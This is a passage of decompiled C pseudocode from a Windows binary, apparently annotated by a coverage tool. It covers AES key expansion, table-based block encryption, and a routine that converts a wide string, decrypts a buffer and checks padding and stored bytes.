    v23 = *(_DWORD *)((unsigned int)*(_BYTE *)((v21 >> 24) * 4 + (int)&byte_4409d0) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)*(_BYTE *)((unsigned int)*(_BYTE *)(v10 + 27) * 4 + (int)&byte_4409d0) * 4 + (int)&dword_4415d0);
    v24 = (int)v23 ^ *(int *)((unsigned int)*(_BYTE *)((unsigned int)*(_BYTE *)(v10 + 28) * 4 + (int)&byte_4409d0) * 4 + (int)&dword_4411d0) ^ *(int *)((unsigned int)*(_BYTE *)((unsigned int)(unsigned __int8)v21 * 4 + (int)&byte_4409d0) * 4 + (int)&dword_4419d0);
    *(int *)(v10 + 26) = v24;
    v11--;
    v10 = v13;
  } while (v11 != 0);
  return v1;
}


int __cdecl sub_401096(int a1, int a2, int a3)
{
  int v1;
  int v2;
  int v3;
  int v4;
  unsigned __int8 v5;
  unsigned __int8 v6;
  int v7;
  unsigned __int8 v8;
  unsigned int v9;
  int v10;
  unsigned __int8 v11;
  unsigned __int8 v12;
  int v13;
  unsigned __int8 v14;
  unsigned int v15;
  int v16;
  unsigned __int8 v17;
  unsigned __int8 v18;
  int v19;
  unsigned __int8 v20;
  unsigned int v21;
  unsigned int v22;
  unsigned int v23;
  unsigned int v24;
  unsigned int v25;
  unsigned int v26;
  int v27;
  int v28;
  int v29;
  unsigned int v30;
  unsigned int v31;
  unsigned int v32;
  unsigned int v33;
  unsigned int v34;
  unsigned int v35;
  unsigned int v36;
  int v37;
  int v38;
  int v39;
  int v40;
  unsigned int v41;
  unsigned int v42;
  unsigned int v43;
  unsigned int v44;
  unsigned int v45;
  unsigned int v46;
  unsigned int v47;
  unsigned int v48;
  unsigned int v49;
  int v50;
  int v51;
  int v52;
  unsigned int v53;
  unsigned int v54;
  unsigned int v55;
  unsigned int v56;
  unsigned int v57;
  unsigned int v58;
  unsigned int v59;
  unsigned int v60;
  unsigned int v61;
  unsigned int v62;
  unsigned int v63;
  unsigned int v64;
  unsigned int v65;
  int v66;
  int v67;
  unsigned int v68;
  int v69;
  unsigned int v70;
  unsigned int v71;
  unsigned int v72;
  unsigned int v73;
  unsigned int v74;

  v1 = ((int)*(_BYTE *)a2 << 8 ^ (int)*(_BYTE *)(a2 + 1)) << 8 ^ (int)*(_BYTE *)(a2 + 2);
  v2 = a1 + 4;
  *(int *)a1 = v1 << 8 ^ (unsigned int)*(_BYTE *)(a2 + 3);
  v3 = ((int)*(_BYTE *)(a2 + 4) << 8 ^ (int)*(_BYTE *)(a2 + 5)) << 8 ^ (int)*(_BYTE *)(a2 + 6);
  *(int *)v2 = v3 << 8 ^ (unsigned int)*(_BYTE *)(a2 + 7);
  v4 = ((int)*(_BYTE *)(a2 + 8) << 8 ^ (int)*(_BYTE *)(a2 + 9)) << 8 ^ (int)*(_BYTE *)(a2 + 10);
  *(int *)(a1 + 8) = v4 << 8 ^ (unsigned int)*(_BYTE *)(a2 + 11);
  v5 = *(_BYTE *)(a2 + 13);
  v6 = *(_BYTE *)(a2 + 14);
  v7 = ((int)*(_BYTE *)(a2 + 12) << 8 ^ (int)v5) << 8 ^ (int)v6;
  v8 = *(_BYTE *)(a2 + 15);
  v9 = (unsigned int)v7 << 8 ^ (unsigned int)v8;
  *(_DWORD *)(a1 + 12) = v9;
  if (a3 != 128) {
    // never ran
    v10 = ((int)*(_BYTE *)(a2 + 16) << 8 ^ (int)*(_BYTE *)(a2 + 17)) << 8 ^ (int)*(_BYTE *)(a2 + 18);
    *(int *)(a1 + 16) = v10 << 8 ^ (unsigned int)*(_BYTE *)(a2 + 19);
    v11 = *(_BYTE *)(a2 + 21);
    v12 = *(_BYTE *)(a2 + 22);
    v13 = ((int)*(_BYTE *)(a2 + 20) << 8 ^ (int)v11) << 8 ^ (int)v12;
    v14 = *(_BYTE *)(a2 + 23);
    v15 = (unsigned int)v13 << 8 ^ (unsigned int)v14;
    *(_DWORD *)(a1 + 20) = v15;
    if (a3 != 192) {
      v16 = ((int)*(_BYTE *)(a2 + 24) << 8 ^ (int)*(_BYTE *)(a2 + 25)) << 8 ^ (int)*(_BYTE *)(a2 + 26);
      *(int *)(a1 + 24) = v16 << 8 ^ (unsigned int)*(_BYTE *)(a2 + 27);
      v17 = *(_BYTE *)(a2 + 29);
      v18 = *(_BYTE *)(a2 + 30);
      v19 = ((int)*(_BYTE *)(a2 + 28) << 8 ^ (int)v17) << 8 ^ (int)v18;
      v20 = *(_BYTE *)(a2 + 31);
      v21 = (unsigned int)v19 << 8 ^ (unsigned int)v20;
      *(_DWORD *)(a1 + 28) = v21;
      if (a3 != 256) {
        return 0;
      }
      v22 = (*(_DWORD *)((unsigned int)v17 * 4 + (int)&byte_4409d0) ^ 0x1000000) & 0xff000000U ^ *(_DWORD *)((unsigned int)v18 * 4 + (int)&byte_4409d0) & 0xff0000;
      v23 = v22 ^ *(_BYTE *)((v21 >> 24) * 4 + (int)&byte_4409d0) ^ *(_DWORD *)((unsigned int)v20 * 4 + (int)&byte_4409d0) & 0xff00;
      v24 = v23 ^ *(_DWORD *)a1;
      v25 = *(_DWORD *)v2 ^ v24;
      *(_DWORD *)(a1 + 32) = v24;
      v26 = *(_DWORD *)(a1 + 8) ^ v25;
      *(_DWORD *)(a1 + 36) = v25;
      v27 = *(int *)(a1 + 12) ^ (int)v26;
      *(_DWORD *)(a1 + 40) = v26;
      *(int *)(a1 + 44) = v27;
      v28 = a1 + 48;
      for (v29 = (int)&byte_4421d4; v29 != (int)&unk_4421ec; v29 += 4) {
        v30 = *(_DWORD *)(v28 - 4);
        v31 = *(_DWORD *)((unsigned int)(unsigned __int8)(v30 >> 16) * 4 + (int)&byte_4409d0) & 0xff0000 ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v30 >> 8) * 4 + (int)&byte_4409d0) & 0xff00;
        v32 = v31 ^ *(_DWORD *)((v30 >> 24) * 4 + (int)&byte_4409d0) & 0xff000000U ^ (unsigned int)*(_BYTE *)((unsigned int)(unsigned __int8)v30 * 4 + (int)&byte_4409d0);
        v33 = v32 ^ *(_DWORD *)(v28 - 32);
        v34 = *(_DWORD *)(v28 - 28) ^ v33;
        *(_DWORD *)v28 = v33;
        *(_DWORD *)(v28 + 4) = v34;
        v35 = *(_DWORD *)(v28 - 24) ^ v34;
        v36 = *(_DWORD *)(v28 - 20) ^ v35;
        *(_DWORD *)(v28 + 8) = v35;
        *(_DWORD *)(v28 + 12) = v36;
        v37 = (int)(unsigned __int8)(v36 >> 8) * 4;
        v38 = (int)(unsigned __int8)(v36 >> 16) * 4;
        v39 = (int)(v36 >> 24) * 4 + (int)&byte_4409d0;
        v40 = (int)(unsigned __int8)v36 * 4;
        v41 = *(_DWORD *)(v37 + (int)&byte_4409d0) & 0xff0000 ^ *(_DWORD *)(v38 + (int)&byte_4409d0) & 0xff000000U ^ (unsigned int)*(_BYTE *)v39 ^ *(_DWORD *)(v40 + (int)&byte_4409d0) & 0xff00 ^ *(_DWORD *)(v28 - 16);
        v42 = v41 ^ *(_DWORD *)v29;
        *(_DWORD *)(v28 + 16) = v42;
        v43 = *(_DWORD *)(v28 - 12) ^ v42;
        *(_DWORD *)(v28 + 20) = v43;
        v44 = *(_DWORD *)(v28 - 8) ^ v43;
        *(_DWORD *)(v28 + 24) = v44;
        *(int *)(v28 + 28) = v30 ^ v44;
        v28 += 32;
      }
      return 14;
    }
    v45 = (*(_DWORD *)((unsigned int)v11 * 4 + (int)&byte_4409d0) ^ 0x1000000) & 0xff000000U ^ *(_DWORD *)((unsigned int)v12 * 4 + (int)&byte_4409d0) & 0xff0000;
    v46 = v45 ^ *(_BYTE *)((v15 >> 24) * 4 + (int)&byte_4409d0) ^ *(_DWORD *)((unsigned int)v14 * 4 + (int)&byte_4409d0) & 0xff00;
    v47 = v46 ^ *(_DWORD *)a1;
    v48 = *(_DWORD *)v2 ^ v47;
    *(_DWORD *)(a1 + 24) = v47;
    *(_DWORD *)(a1 + 28) = v48;
    v49 = *(_DWORD *)(a1 + 8) ^ v48;
    v50 = *(int *)(a1 + 12) ^ (int)v49;
    *(_DWORD *)(a1 + 32) = v49;
    *(int *)(a1 + 36) = v50;
    v51 = a1 + 40;
    for (v52 = (int)&byte_4421d4; v52 != (int)&unk_4421f0; v52 += 4) {
      v53 = *(_DWORD *)(v51 - 4);
      v54 = *(_DWORD *)(v51 - 24) ^ v53;
      v55 = *(_DWORD *)(v51 - 20) ^ v54;
      *(_DWORD *)v51 = v54;
      *(_DWORD *)(v51 + 4) = v55;
      v56 = *(_DWORD *)((unsigned int)(unsigned __int8)(v55 >> 8) * 4 + (int)&byte_4409d0) & 0xff0000 ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v55 >> 16) * 4 + (int)&byte_4409d0) & 0xff000000U;
      v57 = v56 ^ *(_BYTE *)((v55 >> 24) * 4 + (int)&byte_4409d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v55 * 4 + (int)&byte_4409d0) & 0xff00;
      v58 = v57 ^ *(_DWORD *)(v51 - 16) ^ *(_DWORD *)v52;
      *(_DWORD *)(v51 + 8) = v58;
      v59 = *(_DWORD *)(v51 - 12) ^ v58;
      *(_DWORD *)(v51 + 12) = v59;
      v60 = *(_DWORD *)(v51 - 8) ^ v59;
      *(_DWORD *)(v51 + 16) = v60;
      *(int *)(v51 + 20) = v53 ^ v60;
      v51 += 24;
    }
    return 12;
  }
  v61 = (*(_DWORD *)((unsigned int)v5 * 4 + (int)&byte_4409d0) ^ 0x1000000) & 0xff000000U ^ *(_DWORD *)((unsigned int)v6 * 4 + (int)&byte_4409d0) & 0xff0000;
  v62 = v61 ^ *(_BYTE *)((v9 >> 24) * 4 + (int)&byte_4409d0) ^ *(_DWORD *)((unsigned int)v8 * 4 + (int)&byte_4409d0) & 0xff00;
  v63 = v62 ^ *(_DWORD *)a1;
  v64 = *(_DWORD *)v2 ^ v63;
  *(_DWORD *)(a1 + 16) = v63;
  *(_DWORD *)(a1 + 20) = v64;
  v65 = *(_DWORD *)(a1 + 8) ^ v64;
  *(_DWORD *)(a1 + 24) = v65;
  v66 = (int)v9 ^ (int)v65;
  *(int *)(a1 + 28) = v66;
  for (v67 = (int)&byte_4421d4; v67 != (int)&unk_4421f8; v67 += 4) {
    // never ran
    v68 = *(_DWORD *)(v2 + 24);
    v69 = v2 + 16;
    v70 = *(_DWORD *)((unsigned int)(unsigned __int8)(v68 >> 8) * 4 + (int)&byte_4409d0) & 0xff0000 ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v68 >> 16) * 4 + (int)&byte_4409d0) & 0xff000000U;
    v71 = v70 ^ *(_BYTE *)((v68 >> 24) * 4 + (int)&byte_4409d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v68 * 4 + (int)&byte_4409d0) & 0xff00;
    v72 = v71 ^ *(_DWORD *)(v2 + 12) ^ *(_DWORD *)v67;
    *(_DWORD *)(v2 + 28) = v72;
    v73 = *(_DWORD *)v69 ^ v72;
    *(_DWORD *)(v2 + 32) = v73;
    v74 = *(_DWORD *)(v2 + 20) ^ v73;
    *(_DWORD *)(v2 + 36) = v74;
    *(int *)(v2 + 40) = v68 ^ v74;
    v2 = v69;
  }
  return 10;
}


int __cdecl sub_4010af(int a1, int a2, unsigned __int16 a3, int a4, int a5)
{
  typedef struct {
    unsigned __int8 unknown_0[8];
    unsigned __int16 f_8;
    unsigned __int16 f_a;
    int f_c;
    unsigned __int8 unknown_10[112];
    unsigned __int16 f_80;
    unsigned __int8 unknown_82[2];
    int f_84;
    unsigned __int8 unknown_88[136];
    unsigned __int16 f_110;
    unsigned __int8 unknown_112[2];
    int f_114;
    unsigned __int8 unknown_118[8];
  } LocalFrame;
  __int64 v1;
  int v2;
  int v3;
  int v4;
  int v5;
  _BYTE var_148 [4];
  int var_144 [8];
  LocalFrame frame;

  v1 = sub_40f1b0(&frame, 0, 288);
  frame.f_8 = a3;
  frame.f_c = a4;
  v2 = a4;
  while (*(_BYTE *)v2 != 0) {
    // never ran
    v2++;
  }
  frame.f_84 = (int)"text/html";
  frame.f_a = (unsigned __int16)(v2 - a4);
  frame.f_80 = 9;
  if (a5 == 0) {
    // never ran
    v3 = a4 + 1;
  }
  else {
    // never ran
    var_144[0] = 0;
    var_144[2] = a5;
    for (v4 = a5; *(_BYTE *)v4 != 0; v4++) {
    }
    frame.f_110 = 1;
    var_144[3] = v4 - a5;
    frame.f_114 = (int)var_144;
    v3 = a5 + 1;
  }
  v5 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int, int, int, int, int, int, int, int, int, int))dword_45be68[0])(v3,(int)((unsigned __int64)v1 >> 32), a1,*(int *)(a2 + 16),*(int *)(a2 + 20), 0,&frame, 0, var_148, 0, 0, 0, 0);
  return v5;
}


void __cdecl sub_4010cd(void)
{
  int v1;

  v1 = dword_45be4c;
  if (v1 == 0) {
    // never ran
    return;
  }
  sub_40e65e(v1);
  return;
}


int __cdecl sub_4010d7(int a1, int a2)
{
  typedef struct {
    int f_0;
    int f_4;
    int f_8;
    int f_c;
    int f_10;
    int f_14;
    int f_18;
    int f_1c;
  } LocalFrame;
  typedef struct {
    int f_0;
    int f_4;
    int f_8;
    int f_c;
    int f_10;
  } LocalFrame2;
  unsigned int length;
  int v2;
  int heap;
  int length2;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  unsigned int length3;
  int heap2;
  int v13;
  int v14;
  int length4;
  int v16;
  unsigned int v17;
  int v18;
  int v19;
  int v20;
  unsigned __int8 v21;
  int v22;
  int v23;
  int v24;
  int v25;
  int v26;
  unsigned int v27;
  int v28;
  int heap3;
  LocalFrame frame;
  LocalFrame2 frame2;
  _BYTE var_17C [376];

  frame.f_1c = 0;
  frame.f_18 = 0;
  frame.f_14 = 0;
  frame.f_10 = 0;
  frame.f_c = -1;
  frame.f_8 = a2;
  frame.f_4 = 0;
  frame.f_0 = 1;
  frame2.f_8 = a1;
  frame2.f_0 = 0;
  length = WideCharToMultiByte(1, 0, a2,-1, 0, 0, 0, 0);
  if (length == 0) {
    // never ran
    v2 = 0;
  }
  else {
    // never ran
    frame.f_1c = length;
    frame.f_18 = 8;
    heap = GetProcessHeap();
    frame.f_14 = heap;
    v2 = HeapAlloc(heap, frame.f_18, frame.f_1c);
    if (v2 != 0) {
      frame.f_1c = 0;
      *(__int64 *)((int)&frame + 0x14) = length;
      frame.f_10 = v2;
      frame.f_c = -1;
      frame.f_8 = a2;
      frame.f_4 = 0;
      frame.f_0 = 1;
      length2 = WideCharToMultiByte(1, 0, a2,-1, v2, frame.f_14, frame.f_18, 0);
      frame2.f_c = length2;
      if (length2 != 0) {
        frame.f_1c = (int)&frame2;
        v5 = length2 - 1;
        frame.f_18 = v5;
        frame.f_14 = v2;
        v6 = sub_401028(v2, v5,&frame2);
        if (v6 == 0) {
          goto LABEL_407c46;
        }
        v7 = frame2.f_0;
        if (v7 != 0) {
          v8 = v7 + 1;
          frame.f_1c = v8;
          frame.f_18 = v6;
          v9 = sub_40e696(v6, v8);
          frame2.f_10 = v9;
          if (v9 != 0) {
            frame2.f_4 = v9;
            *(_BYTE *)(frame2.f_0 + v9) = 0;
            if ((unsigned __int8)((unsigned __int8)frame2.f_0 & 0xf) == 0) {
              frame.f_1c = 0;
              frame.f_18 = 0;
              frame.f_14 = 0;
              frame.f_10 = 0;
              frame.f_c = -1;
              v10 = frame2.f_8;
              frame.f_8 = v10;
              frame.f_4 = 0;
              frame.f_0 = 1;
              length3 = WideCharToMultiByte(1, 0, v10,-1, 0, 0, 0, 0);
              if (length3 != 0) {
                if (length3 > (unsigned int)frame2.f_c) {
                  frame.f_1c = length3;
                  frame.f_18 = v2;
                  frame.f_14 = 0;
                  heap2 = GetProcessHeap();
                  frame.f_10 = heap2;
                  v13 = HeapReAlloc(heap2, frame.f_14, frame.f_18, frame.f_1c);
                  if (v13 == 0) {
                    goto LABEL_407c40;
                  }
                  v2 = v13;
                }
                frame.f_1c = 0;
                *(__int64 *)((int)&frame + 0x14) = length3;
                frame.f_10 = v2;
                frame.f_c = -1;
                v14 = frame2.f_8;
                frame.f_8 = v14;
                frame.f_4 = 0;
                frame.f_0 = 1;
                length4 = WideCharToMultiByte(1, 0, v14,-1, v2, frame.f_14, frame.f_18, 0);
                if (length4 != 0) {
                  frame.f_1c = (int)var_17C + 0x158;
                  frame.f_18 = v2;
                  sub_4010fa(v2,(int)var_17C + 0x158);
                  frame.f_14 = 256;
                  frame.f_10 = (int)var_17C + 0x158;
                  frame.f_c = (int)var_17C + 0x68;
                  v16 = sub_40108c((int)var_17C + 0x68,(int)var_17C + 0x158, 256);
                  v17 = (unsigned int)frame2.f_0;
                  frame2.f_c = v16;
                  v18 = (int)(v17 >> 4);
                  frame2.f_8 = v18;
                  if (v18 != 0 && v18 != 1) {
                    v19 = v9 + 16;
                    v20 = v18 - 1;
                    do {
                      frame.f_1c = v19;
                      frame.f_18 = v19;
                      frame.f_14 = v16;
                      frame.f_10 = (int)var_17C + 0x68;
                      sub_4010eb((int)var_17C + 0x68, v16, v19, v19);
                      v20--;
                      v19 += 16;
                    } while (v20 != 0);
                    v18 = frame2.f_8;
                    v9 = frame2.f_10;
                    v17 = frame2.f_0;
                  }
                  v21 = *(_BYTE *)(v9 + v18 * 16 - 1);
                  if (v21 <= 16) {
                    v22 = v9 + 16;
                    *(_BYTE *)(v17 - v21 + v9) = 0;
                    v23 = frame2.f_0 - 16;
                    frame.f_1c = v23;
                    frame.f_18 = v22;
                    v24 = sub_40f043(v22, v23);
                    frame.f_14 = (int)var_17C;
                    sub_4010dc(var_17C);
                    frame.f_10 = v24;
                    frame.f_c = v22;
                    frame.f_8 = (int)var_17C;
                    sub_401104(var_17C, v22, v24);
                    frame.f_4 = (int)var_17C;
                    sub_401140(var_17C);
                    v25 = (int)var_17C + 0x58;
                    v26 = v9;
                    for (v27 = 12; v27 < 0xfffffffcU || v27 > 0xffffffffU; v27 -= 4) {
                      v28 = *(int *)v25;
                      if (v28 != *(int *)v26) {
                        if ((unsigned __int8)v28 != *(_BYTE *)v26 || (*(_BYTE *)(v25 + 1) != *(_BYTE *)(v26 + 1) || (*(_BYTE *)(v25 + 2) != *(_BYTE *)(v26 + 2) || *(_BYTE *)(v25 + 3) != *(_BYTE *)(v26 + 3)))) {
                          goto LABEL_407c2e;
                        }
                        goto LABEL_407c51;
                      }
                      v25 += 4;
                      v26 += 4;
                    }
                    goto LABEL_407c51;
                  }
LABEL_407c2e:
                  v6 = frame2.f_4;
                  goto LABEL_407c46;
                }
              }
            }
LABEL_407c40:
            v6 = v9;
            goto LABEL_407c46;
          }
        }
        frame.f_1c = 0;
        sub_40e65e(0);
        goto LABEL_407c46;
      }
    }
  }
  v6 = 0;
LABEL_407c46:
  frame.f_1c = v6;
  sub_40e65e(v6);
  v9 = 0;
LABEL_407c51:
  if (v2 == 0) {
    // never ran
    return v9;
  }
  frame.f_1c = v2;
  frame.f_18 = 0;
  heap3 = GetProcessHeap();
  frame.f_14 = heap3;
  HeapFree(heap3, frame.f_18, frame.f_1c);
  return v9;
}


int __cdecl sub_4010dc(int a1)
{

  *(int *)(a1 + 4) = 0;
  *(int *)a1 = 0;
  *(int *)(a1 + 8) = 1;
  *(int *)(a1 + 12) = 2;
  *(int *)(a1 + 16) = 3;
  *(int *)(a1 + 20) = 4;
  return a1;
}


int __cdecl sub_4010eb(int a1, int a2, int a3, int a4)
{
  int v1;
  unsigned int v2;
  int v3;
  unsigned int v4;
  int v5;
  unsigned int v6;
  int v7;
  unsigned int v8;
  unsigned int v9;
  unsigned int v10;
  unsigned int v11;
  unsigned int v12;
  unsigned int v13;
  unsigned int v14;
  unsigned int v15;
  unsigned int v16;
  unsigned int v17;
  unsigned int v18;
  unsigned int v19;
  unsigned int v20;
  unsigned int v21;
  unsigned int v22;
  unsigned int v23;
  unsigned int v24;
  unsigned int v25;
  unsigned int v26;
  unsigned int v27;
  unsigned int v28;
  unsigned int v29;
  unsigned int v30;
  unsigned int v31;
  unsigned int v32;
  unsigned int v33;
  unsigned int v34;
  unsigned int v35;
  unsigned int v36;
  unsigned int v37;
  unsigned int v38;
  unsigned int v39;
  unsigned int v40;
  unsigned int v41;
  unsigned int v42;
  unsigned int v43;
  unsigned int v44;
  unsigned int v45;
  unsigned int v46;
  unsigned int v47;
  unsigned int v48;
  unsigned int v49;
  unsigned int v50;
  unsigned int v51;
  unsigned int v52;
  unsigned int v53;
  unsigned int v54;
  unsigned int v55;
  unsigned int v56;
  unsigned int v57;
  unsigned int v58;
  unsigned int v59;
  unsigned int v60;
  unsigned int v61;
  unsigned int v62;
  unsigned int v63;
  unsigned int v64;
  unsigned int v65;
  unsigned int v66;
  unsigned int v67;
  unsigned int v68;
  unsigned int v69;
  unsigned int v70;
  unsigned int v71;
  unsigned int v72;
  unsigned int v73;
  unsigned int v74;
  unsigned int v75;
  unsigned int v76;
  unsigned int v77;
  unsigned int v78;
  unsigned int v79;
  unsigned int v80;
  unsigned int v81;
  unsigned int v82;
  unsigned int v83;
  unsigned int v84;
  unsigned int v85;
  unsigned int v86;
  unsigned int v87;
  unsigned int v88;
  unsigned int v89;
  unsigned int v90;
  unsigned int v91;
  unsigned int v92;
  unsigned int v93;
  unsigned int v94;
  unsigned int v95;
  unsigned int v96;
  unsigned int v97;
  unsigned int v98;
  unsigned int v99;
  unsigned int v100;
  unsigned int v101;
  unsigned int v102;
  unsigned int v103;
  unsigned int v104;
  unsigned int v105;
  unsigned int v106;
  unsigned int v107;
  unsigned int v108;
  unsigned int v109;
  unsigned int v110;
  unsigned int v111;
  unsigned int v112;
  unsigned int v113;
  unsigned int v114;
  unsigned int v115;
  unsigned int v116;
  unsigned int v117;
  unsigned int v118;
  unsigned int v119;
  unsigned int v120;
  unsigned int v121;
  unsigned int v122;
  unsigned int v123;
  unsigned int v124;
  unsigned int v125;
  unsigned int v126;
  unsigned int v127;
  unsigned int v128;
  unsigned int v129;
  unsigned int v130;
  unsigned int v131;
  unsigned int v132;
  unsigned int v133;
  unsigned int v134;
  unsigned int v135;
  unsigned int v136;
  unsigned int v137;
  unsigned int v138;
  unsigned int v139;
  unsigned int v140;
  unsigned int v141;
  unsigned int v142;
  unsigned int v143;
  unsigned int v144;
  unsigned int v145;
  unsigned int v146;
  unsigned int v147;
  unsigned int v148;
  unsigned int v149;
  unsigned int v150;
  unsigned int v151;
  unsigned int v152;
  unsigned int v153;
  unsigned int v154;
  unsigned int v155;
  unsigned int v156;
  unsigned int v157;
  unsigned int v158;
  unsigned int v159;
  unsigned int v160;
  unsigned int v161;
  unsigned int v162;
  unsigned int v163;
  unsigned int v164;
  int v165;
  unsigned int v166;
  int v167;
  unsigned int v168;
  int v169;
  unsigned __int8 v170;
  unsigned __int8 v171;
  unsigned __int8 v172;
  unsigned __int8 v173;
  unsigned int v174;
  int v175;
  unsigned __int8 v176;
  unsigned __int8 v177;
  unsigned __int8 v178;
  unsigned __int8 v179;
  unsigned int v180;
  unsigned int v181;
  unsigned __int8 v182;
  unsigned __int8 v183;
  unsigned __int8 v184;
  int v185;
  unsigned __int8 v186;

  v1 = ((int)*(_BYTE *)a3 << 8 ^ (int)*(_BYTE *)(a3 + 1)) << 8 ^ (int)*(_BYTE *)(a3 + 2);
  v2 = (unsigned int)v1 << 8 ^ (unsigned int)*(_BYTE *)(a3 + 3) ^ *(_DWORD *)a1;
  v3 = ((int)*(_BYTE *)(a3 + 4) << 8 ^ (int)*(_BYTE *)(a3 + 5)) << 8 ^ (int)*(_BYTE *)(a3 + 6);
  v4 = (unsigned int)v3 << 8 ^ (unsigned int)*(_BYTE *)(a3 + 7) ^ *(_DWORD *)(a1 + 4);
  v5 = ((int)*(_BYTE *)(a3 + 8) << 8 ^ (int)*(_BYTE *)(a3 + 9)) << 8 ^ (int)*(_BYTE *)(a3 + 10);
  v6 = (unsigned int)v5 << 8 ^ (unsigned int)*(_BYTE *)(a3 + 11) ^ *(_DWORD *)(a1 + 8);
  v7 = ((int)*(_BYTE *)(a3 + 12) << 8 ^ (int)*(_BYTE *)(a3 + 13)) << 8 ^ (int)*(_BYTE *)(a3 + 14);
  v8 = (unsigned int)v7 << 8 ^ (unsigned int)*(_BYTE *)(a3 + 15) ^ *(_DWORD *)(a1 + 12);
  v9 = *(_DWORD *)((unsigned int)(unsigned __int8)(v8 >> 16) * 4 + (int)&dword_4411d0);
  v10 = *(_DWORD *)((unsigned int)(unsigned __int8)(v6 >> 8) * 4 + (int)&dword_4415d0);
  v11 = v9 ^ v10 ^ *(_DWORD *)((v2 >> 24) * 4 + (int)&dword_440dd0);
  v12 = *(_DWORD *)((unsigned int)(unsigned __int8)v4 * 4 + (int)&dword_4419d0);
  v13 = v11 ^ v12 ^ *(_DWORD *)(a1 + 16);
  v14 = *(_DWORD *)((unsigned int)(unsigned __int8)(v8 >> 8) * 4 + (int)&dword_4415d0);
  v15 = v14 ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v2 >> 16) * 4 + (int)&dword_4411d0);
  v16 = v15 ^ *(_DWORD *)((v4 >> 24) * 4 + (int)&dword_440dd0);
  v17 = *(_DWORD *)((unsigned int)(unsigned __int8)v6 * 4 + (int)&dword_4419d0);
  v18 = *(_DWORD *)((unsigned int)(unsigned __int8)(v4 >> 16) * 4 + (int)&dword_4411d0);
  v19 = v16 ^ v17 ^ *(_DWORD *)(a1 + 20);
  v20 = v18 ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v2 >> 8) * 4 + (int)&dword_4415d0);
  v21 = v20 ^ *(_DWORD *)((v6 >> 24) * 4 + (int)&dword_440dd0);
  v22 = *(_DWORD *)((unsigned int)(unsigned __int8)(v6 >> 16) * 4 + (int)&dword_4411d0);
  v23 = *(_DWORD *)((unsigned int)(unsigned __int8)v8 * 4 + (int)&dword_4419d0);
  v24 = v21 ^ v23 ^ *(_DWORD *)(a1 + 24);
  v25 = *(_DWORD *)((unsigned int)(unsigned __int8)(v4 >> 8) * 4 + (int)&dword_4415d0);
  v26 = v22 ^ v25 ^ *(_DWORD *)((v8 >> 24) * 4 + (int)&dword_440dd0);
  v27 = v26 ^ *(_DWORD *)((unsigned int)(unsigned __int8)v2 * 4 + (int)&dword_4419d0);
  v28 = v27 ^ *(_DWORD *)(a1 + 28);
  v29 = *(_DWORD *)((unsigned int)(unsigned __int8)(v28 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v24 >> 8) * 4 + (int)&dword_4415d0);
  v30 = v29 ^ *(_DWORD *)((v13 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v19 * 4 + (int)&dword_4419d0);
  v31 = v30 ^ *(_DWORD *)(a1 + 32);
  v32 = *(_DWORD *)((unsigned int)(unsigned __int8)(v28 >> 8) * 4 + (int)&dword_4415d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v13 >> 16) * 4 + (int)&dword_4411d0);
  v33 = v32 ^ *(_DWORD *)((v19 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v24 * 4 + (int)&dword_4419d0);
  v34 = v33 ^ *(_DWORD *)(a1 + 36);
  v35 = *(_DWORD *)((unsigned int)(unsigned __int8)(v19 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v13 >> 8) * 4 + (int)&dword_4415d0);
  v36 = v35 ^ *(_DWORD *)((v24 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v28 * 4 + (int)&dword_4419d0);
  v37 = v36 ^ *(_DWORD *)(a1 + 40);
  v38 = *(_DWORD *)((unsigned int)(unsigned __int8)(v24 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v19 >> 8) * 4 + (int)&dword_4415d0);
  v39 = v38 ^ *(_DWORD *)((v28 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v13 * 4 + (int)&dword_4419d0);
  v40 = v39 ^ *(_DWORD *)(a1 + 44);
  v41 = *(_DWORD *)((unsigned int)(unsigned __int8)(v40 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v37 >> 8) * 4 + (int)&dword_4415d0);
  v42 = v41 ^ *(_DWORD *)((v31 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v34 * 4 + (int)&dword_4419d0);
  v43 = v42 ^ *(_DWORD *)(a1 + 48);
  v44 = *(_DWORD *)((unsigned int)(unsigned __int8)(v40 >> 8) * 4 + (int)&dword_4415d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v31 >> 16) * 4 + (int)&dword_4411d0);
  v45 = v44 ^ *(_DWORD *)((v34 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v37 * 4 + (int)&dword_4419d0);
  v46 = v45 ^ *(_DWORD *)(a1 + 52);
  v47 = *(_DWORD *)((unsigned int)(unsigned __int8)(v34 >> 16) * 4 + (int)&dword_4411d0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)(v31 >> 8) * 4 + (int)&dword_4415d0);
  v48 = v47 ^ *(_DWORD *)((v37 >> 24) * 4 + (int)&dword_440dd0) ^ *(_DWORD *)((unsigned int)(unsigned __int8)v40 * 4 + (int)&dword_4419d0);
  v49 = v48 ^ *(_DWORD *)(a1 + 56);
